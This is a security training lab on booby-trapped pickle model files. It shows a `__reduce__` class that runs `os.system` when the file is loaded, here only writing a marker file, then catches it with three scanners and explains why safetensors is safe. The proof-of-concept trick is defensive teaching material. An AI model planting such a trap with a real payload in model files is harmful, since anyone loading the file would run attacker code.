# Lab 3.6: A booby-trapped model file, and how to catch it

Part of the labs for the book *Practical AI Security Specialist* by Michael Davids.
Repository: https://github.com/michaelolumidedavids/practical-ai-security-labs

| | |
|---|---|
| Time | 30 minutes |
| Level | intermediate |
| Tools | pickle, safetensors, ModelScan, picklescan, fickling |
| Folder | chapter-03/lab-03-06-malicious-model-files |
| Python environment | main lab environment (`~/aisec/venv`) |

**Goal.** Create a model file that runs a command when loaded, watch it run, catch it with three scanners, and see why the safetensors format cannot do this.

## Scenario challenge

**The free model that came with a passenger**

A data scientist downloaded a promising sentiment model from a public hub and loaded it on a shared server. The next day, security saw an unexpected outbound connection from that server. Show the team how a model file can run code when loaded, and build a scan step that would have caught it.

**Your brief**

- Build a malicious pickle model file and a safe safetensors file.
- Load the malicious file and observe the payload run.
- Scan all files with ModelScan, picklescan and fickling before loading.

**Done when**

- You see the harmless payload execute on load.
- All three scanners flag the malicious file and pass the safe one.
- You can explain why safetensors cannot carry code.

Try to build it yourself first. The solution walkthrough below shows one complete way to do it.

## Files in this folder

- `lab3_6_load_test.py`
- `lab3_6_make_models.py`

## Before you start

1. Open a terminal in the lab VM: press Ctrl + Alt + T.
2. Go to the lab folder, switch on the right Python environment and list the files:

   ```bash
   cd ~/aisec/labs/chapter-03/lab-03-06-malicious-model-files
   source ~/aisec/venv/bin/activate
   ls
   ```
   Your prompt now starts with `(venv)`.

## Solution walkthrough

### Step 1: How the trap works

Python's **pickle** format does not store data only; it stores instructions for rebuilding objects. A class can say "to rebuild me, call this function", and the loader obeys. The lab's trap calls `os.system` with a harmless command that writes a marker file:

*lab3_6_make_models.py (the trap):*
```
class Trap:
    def __reduce__(self):
        return (os.system, ("echo 'model loaded: code ran' > /tmp/lab3_6_pwned.txt",))
```

### Step 2: Build and load the three files

```bash
python lab3_6_make_models.py
for m in honest_model.pkl evil_model.pkl honest_model.safetensors; do
  echo "== $m"; python lab3_6_load_test.py models/$m
done
```

*Output:*
```text
evil_model.pkl                      385 bytes
honest_model.pkl                    281 bytes
honest_model.safetensors            216 bytes
== honest_model.pkl
Loaded keys: ['layer1', 'bias1']
Hidden code ran? no
== evil_model.pkl
Loaded keys: ['weights', 'surprise']
Hidden code ran? YES, see /tmp/lab3_6_pwned.txt
== honest_model.safetensors
Loaded keys: ['bias1', 'layer1']
Hidden code ran? no
```

Simply *loading* the evil file ran a command. A real attacker would open a reverse shell or steal credentials instead.

### Step 3: Scan before you load

```bash
modelscan -p models/
picklescan --path models/
fickling --check-safety --print-results models/evil_model.pkl
```

*Output (excerpts):*
```text
--- CRITICAL ---
Unsafe operator found:
  - Severity: CRITICAL
  - Description: Use of unsafe operator 'system' from module 'posix'
  - Source: .../models/evil_model.pkl

/.../models/evil_model.pkl: dangerous import 'posix system' FOUND
Infected files: 1

Call to `system(...)` can execute arbitrary code and is inherently unsafe
`from posix import system` is suspicious and indicative of an overtly malicious pickle file
```

All three tools caught it, and each exits with a non-zero code, so they can stop a CI pipeline (Chapter 4). Note the difference in style: ModelScan and picklescan look for a list of known-dangerous functions, while fickling is stricter and also warns about the honest pickle because it imports NumPy functions. Strict tools catch more and produce more false alarms.

### Step 4: See the payload

```bash
fickling models/evil_model.pkl | tail -3
```

*Output:*
```text
from posix import system
_var6 = system("echo 'model loaded: code ran' > /tmp/lab3_6_pwned.txt")
result0 = {'weights': {'layer1': _var3, 'bias1': _var5}, 'surprise': _var6}
```

fickling decompiles the pickle into readable Python, so you can see exactly what it would do.

## You are done when

You know why pickle files can carry malware, and you caught one with three different scanners.

## Where this fits in the book

This lab is in Chapter 8 (Hands-On Labs). It practises these reading sections:

- Section LLM05 Supply Chain Vulnerabilities: supply chain vulnerabilities in models
- Section 6.2 The AI supply chain: attacks on models in the AI supply chain
- Section LLM10 Model Theft: recognising model file formats

---
The book explains the ideas behind this lab. Found a problem? Run `cd ~/aisec/labs && git pull` to get the latest version of the files.
